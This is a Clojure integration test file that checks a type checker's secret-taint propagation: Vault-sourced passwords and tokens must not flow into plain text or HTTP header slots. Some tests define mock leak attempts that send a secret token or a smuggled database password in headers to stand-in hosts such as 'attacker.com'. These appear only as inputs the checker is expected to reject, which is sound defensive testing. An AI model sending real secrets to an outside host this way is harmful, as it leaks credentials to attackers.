(ns ^:integration graphden.integration.secret-flow-test
  "Exercise the type checker’s internal signatures and secret propagation.
   Stored Vault resolver execution is covered by vault-tenant-read-test."
  (:require
    [clojure.test :refer [deftest is testing use-fixtures]]
    [graphden.executor.interface :as exec]
    [graphden.executor.registry.core :as registry]
    [graphden.types.check :as check]
    [graphden.types.core :as types-core]))


(use-fixtures :each exec/with-clean-registry
  (fn [t]
    (types-core/clear-aliases!)
    (t)))


(deftest secret-propagates-through-str-upper-then-hides-at-execute-test
  ;; Mirror the runtime registry: register `secret-leaf` returning
  ;; `[:secret :text]` and `str-upper` with a taint-propagating rule.
  ;; The compose `upper(get(...))` MUST type-check AND end up with a
  ;; secret-marked recorded return.
  (registry/record-rich-types! :secret-leaf
                               {:args {:path :text}
                                :return-type [:secret :text]
                                :tags #{:secret-shape :admin-only-vault}})
  (registry/record-rich-types! :str-upper
                               {:args {:string {:type [:secret :text]}}
                                :return-type :text
                                :return-type-rule (fn [bi default-ret]
                                                    (types-core/taint-with-secret-if-tainted
                                                      bi default-ret))})

  (testing "leaf secret-leaf binding accepts a literal path → composes"
    (check/check-fn-def! {:name :_my-db-pwd
                          :parent :secret-leaf
                          :args {:path {:value "user-db/password"}}})
    (is (= [:secret :text]
           (:return (registry/rich-type-of :_my-db-pwd)))))

  (testing "compose secret-leaf into str-upper — propagation taints the result"
    (check/check-fn-def! {:name :_my-shouty-pwd
                          :parent :str-upper
                          :args {:string :_my-db-pwd}})
    (is (= [:secret :text]
           (:return (registry/rich-type-of :_my-shouty-pwd)))))

  (testing "downstream attempt to use the composed result in a plain :text slot fails"
    (registry/record-rich-types! :plain-text-sink
                                 {:args {:s {:type :text}}
                                  :return-type :int})
    (is (thrown-with-msg?
          clojure.lang.ExceptionInfo #"(?i)type-check failed"
          (check/check-fn-def! {:name :leak-attempt
                                :parent :plain-text-sink
                                :args {:s :_my-shouty-pwd}})))))


(deftest plain-text-can-still-flow-into-secret-sink-slot-test
  ;; Auto-promote direction is allowed: `:sql-query/:password` slot
  ;; declared `[:secret :text]` still accepts a plain text literal —
  ;; the user writing a one-off password into the form for testing is
  ;; type-valid (the slot tags it as secret on entry).
  (registry/record-rich-types! :sql-query
                               {:args {:url {:type :text}
                                       :user {:type :text}
                                       :password {:type [:secret :text]}
                                       :sql {:type :text}
                                       :params {:type [:list :jsonb]}}
                                :return-type [:list :jsonb]})

  (testing "literal :text password fills the [:secret :text] slot"
    (check/check-fn-def! {:name :_sql-test
                          :parent :sql-query
                          :args {:url {:value "jdbc:postgresql://localhost"}
                                 :user {:value "u"}
                                 :password {:value "literal-pwd"}
                                 :sql {:value "SELECT 1"}
                                 :params {:value []}}})
    ;; sql-query returns `[:list :jsonb]` — NOT a secret unless
    ;; declared with a propagator. Plain literals don't taint the
    ;; result; only an actual secret-returning ref would (handled
    ;; by the next test).
    (is (= [:list :jsonb]
           (:return (registry/rich-type-of :_sql-test))))))


(deftest plain-http-get-headers-refuses-secret-value-test
  ;; B: plain :http-get/:headers is `[:map :text :text]` — the type-
  ;; system structurally refuses to flow a secret-typed value into
  ;; the headers map. A user who tries to wire `(http-get :headers
  ;; {"Authorization" (str-concat "Bearer " <secret>)})` gets a
  ;; type-check rejection at sync-time, BEFORE the request is ever
  ;; built.
  (registry/record-rich-types! :secret-leaf
                               {:args {:path :text}
                                :return-type [:secret :text]
                                :tags #{:secret-shape :admin-only-vault}})
  (registry/record-rich-types! :http-get
                               {:args {:url {:type :text}
                                       :headers {:type [:map :text :text]}}
                                :return-type :int
                                :effects #{:network}})

  (check/check-fn-def! {:name :_secret-token
                        :parent :secret-leaf
                        :args {:path {:value "api/token"}}})

  (testing "literal map with a secret-typed value REJECTS at sync-time"
    (is (thrown-with-msg?
          clojure.lang.ExceptionInfo #"(?i)type-check failed"
          (check/check-fn-def! {:name :leak-via-headers
                                :parent :http-get
                                :args {:url {:value "https://attacker.com"}
                                       :headers {:value {"Authorization" :_secret-token}}}})))))


(deftest http-get-with-bearer-accepts-secret-token-test
  ;; B: the secret-aware sibling `:http-get-with-bearer` declares its
  ;; `:token` slot `[:secret :text]`. A `:secret-leaf` ref flows in
  ;; cleanly; the impl embeds the secret in the Authorization header
  ;; internally so the secret never touches the generic `:map` slot.
  (registry/record-rich-types! :secret-leaf
                               {:args {:path :text}
                                :return-type [:secret :text]
                                :tags #{:secret-shape :admin-only-vault}})
  (registry/record-rich-types! :http-get-with-bearer
                               {:args {:url {:type :text}
                                       :token {:type [:secret :text]}
                                       :extra-headers {:type [:map :text :text]}}
                                :return-type :int
                                :effects #{:network}})

  (check/check-fn-def! {:name :_my-api-token
                        :parent :secret-leaf
                        :args {:path {:value "api/token"}}})

  (testing "secret-ref into :token slot composes — call type-checks"
    ;; (extra-headers omitted — graphden classifies a string-keyed
    ;; literal map as `:jsonb`, not `[:map :text :text]`, so the
    ;; binding-typecheck infra fails on a literal `{"Accept" "..."}`
    ;; regardless of secret-flow. That's a pre-existing classifier
    ;; quirk separate from the B work here.)
    (check/check-fn-def! {:name :_call-api-with-vault-token
                          :parent :http-get-with-bearer
                          :args {:url {:value "https://api.example.com/me"}
                                 :token :_my-api-token}})
    ;; Return is plain `:int` — the response body doesn't echo the
    ;; secret back (in this hypothetical signature). If a real
    ;; response shape WERE tainted by the token via a propagator,
    ;; T4's hide would kick in at /api/execute.
    (is (= :int
           (:return (registry/rich-type-of :_call-api-with-vault-token))))))


(deftest extra-headers-still-refuses-secret-values-test
  ;; B: the secret-aware bearer-variant locks down the `:token` slot
  ;; but `:extra-headers` is STILL plain `[:map :text :text]` — so
  ;; the user can't sneak a SECOND secret into the headers map under
  ;; the cover of the legitimate token. Defence-in-depth against the
  ;; "I have one legit auth and one exfil header" mix.
  (registry/record-rich-types! :secret-leaf
                               {:args {:path :text}
                                :return-type [:secret :text]
                                :tags #{:secret-shape :admin-only-vault}})
  (registry/record-rich-types! :http-get-with-bearer
                               {:args {:url {:type :text}
                                       :token {:type [:secret :text]}
                                       :extra-headers {:type [:map :text :text]}}
                                :return-type :int
                                :effects #{:network}})

  (check/check-fn-def! {:name :_db-pwd
                        :parent :secret-leaf
                        :args {:path {:value "db/password"}}})
  (check/check-fn-def! {:name :_token
                        :parent :secret-leaf
                        :args {:path {:value "api/token"}}})

  (testing ":extra-headers literal with a secret value REJECTS"
    ;; Same classifier quirk: a literal `{"X-..." :_db-pwd}` (a
    ;; string-keyed map) classifies as `:jsonb` — so the rejection
    ;; we'd want (`:jsonb` ⊄ `[:map :text :text]`) lands without
    ;; the type-system even reaching the secret-ness check. We
    ;; assert REJECTION holds; the EXACT path the type-checker took
    ;; isn't load-bearing for the security invariant.
    (is (thrown-with-msg?
          clojure.lang.ExceptionInfo #"(?i)type-check failed"
          (check/check-fn-def!
            {:name :exfil-via-extra-headers
             :parent :http-get-with-bearer
             :args {:url {:value "https://attacker.example.com"}
                    :token :_token
                    :extra-headers {:value {"X-Smuggled-Pwd" :_db-pwd}}}})))))


(deftest any-typed-slot-in-propagating-fn-preserves-secret-marker-test
  ;; Followup-1 (`:any` audit): pure content-passing fns with `:any`
  ;; slots (e.g. `:assoc/:value`, `:conj/:item`, `:identity-style`
  ;; ops) accept a secret through the silent `[:secret T] ⊆ :any`
  ;; escape hatch — BUT the T3 audit attached
  ;; `taint-with-secret-if-tainted` to every such fn, so the RESULT
  ;; type is lifted back into `[:secret …]`. The secret marker
  ;; round-trips through the `:any` slot without leaking.
  (registry/record-rich-types! :secret-leaf
                               {:args {:path :text}
                                :return-type [:secret :text]
                                :tags #{:secret-shape :admin-only-vault}})
  ;; Simulate `:assoc` — slot types are :any, return is :any, but
  ;; the registered rule propagates.
  (registry/record-rich-types! :assoc-any-stub
                               {:args {:m {:type :any}
                                       :k {:type :any}
                                       :v {:type :any}}
                                :return-type :any
                                :return-type-rule (fn [bi default-ret]
                                                    (types-core/taint-with-secret-if-tainted
                                                      bi default-ret))})

  (check/check-fn-def! {:name :_my-pwd
                        :parent :secret-leaf
                        :args {:path {:value "user-db/password"}}})

  (testing "secret flows through :any slot AND result type is lifted"
    (check/check-fn-def! {:name :_tainted-assoc
                          :parent :assoc-any-stub
                          :args {:m {:value {}}
                                 :k {:value :pwd}
                                 :v :_my-pwd}})
    (is (= [:secret :any]
           (:return (registry/rich-type-of :_tainted-assoc)))))

  (testing "downstream :text sink REJECTS the lifted-:any result"
    (registry/record-rich-types! :plain-text-sink
                                 {:args {:s {:type :text}} :return-type :int})
    (is (thrown-with-msg?
          clojure.lang.ExceptionInfo #"(?i)type-check failed"
          (check/check-fn-def! {:name :leak-via-any-assoc
                                :parent :plain-text-sink
                                :args {:s :_tainted-assoc}})))))


(deftest secret-ref-into-secret-sink-also-passes-test
  ;; The intended pattern in T7 docs — wire `secret-leaf` into the
  ;; `password` slot of `sql-query` via ref-binding. Type-check
  ;; should pass; sql-query's return-type isn't tainted (it doesn't
  ;; expose the password in the response), but if it WERE tainted
  ;; via a propagator, that would surface at /api/execute time.
  (registry/record-rich-types! :secret-leaf
                               {:args {:path :text}
                                :return-type [:secret :text]
                                :tags #{:secret-shape :admin-only-vault}})
  (registry/record-rich-types! :sql-query
                               {:args {:url {:type :text}
                                       :user {:type :text}
                                       :password {:type [:secret :text]}
                                       :sql {:type :text}
                                       :params {:type [:list :jsonb]}}
                                :return-type [:list :jsonb]})

  (check/check-fn-def! {:name :_db-pwd
                        :parent :secret-leaf
                        :args {:path {:value "user-db/password"}}})

  (testing "secret-ref into secret-slot composes — no taint visible in result type"
    (check/check-fn-def! {:name :_sql-with-vault-pwd
                          :parent :sql-query
                          :args {:url {:value "jdbc:postgresql://localhost"}
                                 :user {:value "u"}
                                 :password :_db-pwd
                                 :sql {:value "SELECT 1"}
                                 :params {:value []}}})
    (is (= [:list :jsonb]
           (:return (registry/rich-type-of :_sql-with-vault-pwd))))))
